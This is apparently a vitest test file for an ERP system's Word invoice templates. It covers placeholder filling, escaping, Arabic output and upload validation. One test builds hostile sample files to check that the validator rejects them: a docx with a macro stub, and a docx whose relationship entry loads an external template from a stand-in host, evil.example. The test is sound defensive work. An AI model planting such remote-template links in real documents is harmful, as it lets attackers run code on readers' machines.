import { type DocPrintData, WORD_FIELDS, WORD_LINE_FIELDS, unknownPlaceholders, wordTemplateValues } from '@erp/shared';
import PizZip from 'pizzip';
import { describe, expect, it } from 'vitest';
import { checkDocx, fillDocx, fromBase64, sampleDocx, toBase64 } from '../src/lib/wordDocs';

// Word templates (phase 1e): the upload check, filling, and the sample file.

const data: DocPrintData = {
  document: {
    type: 'invoice',
    kind: 'invoice',
    id: 'd1',
    number: 'INV-0007',
    status: 'issued',
    date: '2026-12-01',
    dueDate: '2026-12-31',
    currency: 'EGP',
    netMinor: 100000,
    taxMinor: 14000,
    grossMinor: 114000,
    issuedAt: null,
    orderNumber: 'SO-3',
    invoiceNumber: null,
    reason: null,
  },
  lines: [
    {
      itemId: 'i1',
      sku: 'GLV-001',
      name: 'Gloves <XL> & co',
      uom: 'pair',
      qty: 4,
      unit: null,
      unitFactor: null,
      unitPriceMinor: 25000,
      priceIncludesVat: false,
      taxRate: 14,
      netMinor: 100000,
      taxMinor: 14000,
      taxType: 'T1',
      taxSubType: 'V009',
      etaItemType: null,
      etaItemCode: null,
      etaUnitCode: null,
    },
    {
      itemId: 'i2',
      sku: 'TAP-002',
      name: 'Tape',
      uom: 'roll',
      qty: 1,
      unit: null,
      unitFactor: null,
      unitPriceMinor: 0,
      priceIncludesVat: false,
      taxRate: 0,
      netMinor: 0,
      taxMinor: 0,
      taxType: null,
      taxSubType: null,
      etaItemType: null,
      etaItemCode: null,
      etaUnitCode: null,
    },
  ],
  customer: {
    name: 'A&B <Ltd>',
    contact: null,
    city: 'Cairo',
    phone: null,
    code: 'C-1',
    taxIdType: 'B',
    taxId: '123456789',
    country: 'EG',
    governate: 'Cairo',
    regionCity: 'Nasr City',
    street: '90th St',
    buildingNumber: '5',
  },
  company: { name: 'Demo Trading Co.', legalName: null, taxNumber: '999999999', activityCode: null, vatRegistered: true, branch: null },
  settings: {
    logo: null,
    letterhead: null,
    marginTopMm: 40,
    marginBottomMm: 30,
    headerText: null,
    footerText: 'Thank you',
    bankDetails: null,
    paymentTerms: null,
    language: 'en',
    digits: 'latn',
    layout: 'simple',
  },
};
const text = (bytes: Uint8Array) => new PizZip(bytes).file('word/document.xml')?.asText() ?? '';

describe('Word templates', () => {
  it('the sample passes the check and uses every placeholder we fill', () => {
    const check = checkDocx(sampleDocx());
    expect(check.ok).toBe(true);
    if (!check.ok) return;
    expect(unknownPlaceholders(check.placeholders)).toEqual([]);
    for (const f of [...WORD_FIELDS, ...WORD_LINE_FIELDS]) expect(check.placeholders, f).toContain(f);
  });

  it('fills values escaped, a row per line, and hides parts', () => {
    const out = text(fillDocx(sampleDocx(), wordTemplateValues(data, { language: 'en', dateFormat: 'DD/MM/YYYY', digits: 'latn' })));
    expect(out).toContain('Tax invoice');
    expect(out).toContain('INV-0007');
    expect(out).toContain('01/12/2026');
    expect(out).toContain('1,140.00');
    expect(out).toContain('A&amp;B &lt;Ltd&gt;');
    expect(out).toContain('Gloves &lt;XL&gt; &amp; co');
    expect(out).toContain('TAP-002');
    expect(out).toMatch(/One thousand one hundred forty [A-Za-z ]+ only/); // {total_in_words}
    expect(out).not.toContain('{');
    expect(out).not.toContain('DRAFT');
  });

  it('writes Arabic-Indic digits and Arabic titles when the company chose them', () => {
    const out = text(fillDocx(sampleDocx(), wordTemplateValues(data, { language: 'ar', dateFormat: 'DD/MM/YYYY', digits: 'arab' })));
    expect(out).toContain('فاتورة ضريبية');
    expect(out).toContain('٠١/١٢/٢٠٢٦');
    expect(out).toContain('فقط ألف ومائة وأربعون'); // {total_in_words}
  });

  it('refuses what is not a plain Word file', () => {
    expect(checkDocx(new TextEncoder().encode('not a zip'))).toMatchObject({ ok: false });
    const withMacro = new PizZip(sampleDocx());
    withMacro.file('word/vbaProject.bin', 'x');
    expect(checkDocx(withMacro.generate({ type: 'uint8array' }) as Uint8Array)).toMatchObject({ ok: false });
    const linked = new PizZip(sampleDocx());
    linked.file(
      'word/_rels/document.xml.rels',
      '<Relationships><Relationship Id="r9" Type="http://x/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>',
    );
    expect(checkDocx(linked.generate({ type: 'uint8array' }) as Uint8Array)).toMatchObject({ ok: false });
    const broken = new PizZip(sampleDocx());
    broken.file('word/document.xml', (broken.file('word/document.xml')?.asText() ?? '').replace('{/lines}', ''));
    expect(checkDocx(broken.generate({ type: 'uint8array' }) as Uint8Array)).toMatchObject({ ok: false });
  });

  it('names unknown placeholders (spelling or custom fields that come later)', () => {
    expect(unknownPlaceholders(['total', 'totl', 'cf.truck'])).toEqual(['cf.truck', 'totl']);
  });

  it('turns bytes into base64 and back', () => {
    const b = sampleDocx();
    expect(fromBase64(toBase64(b))).toEqual(b);
  });
});
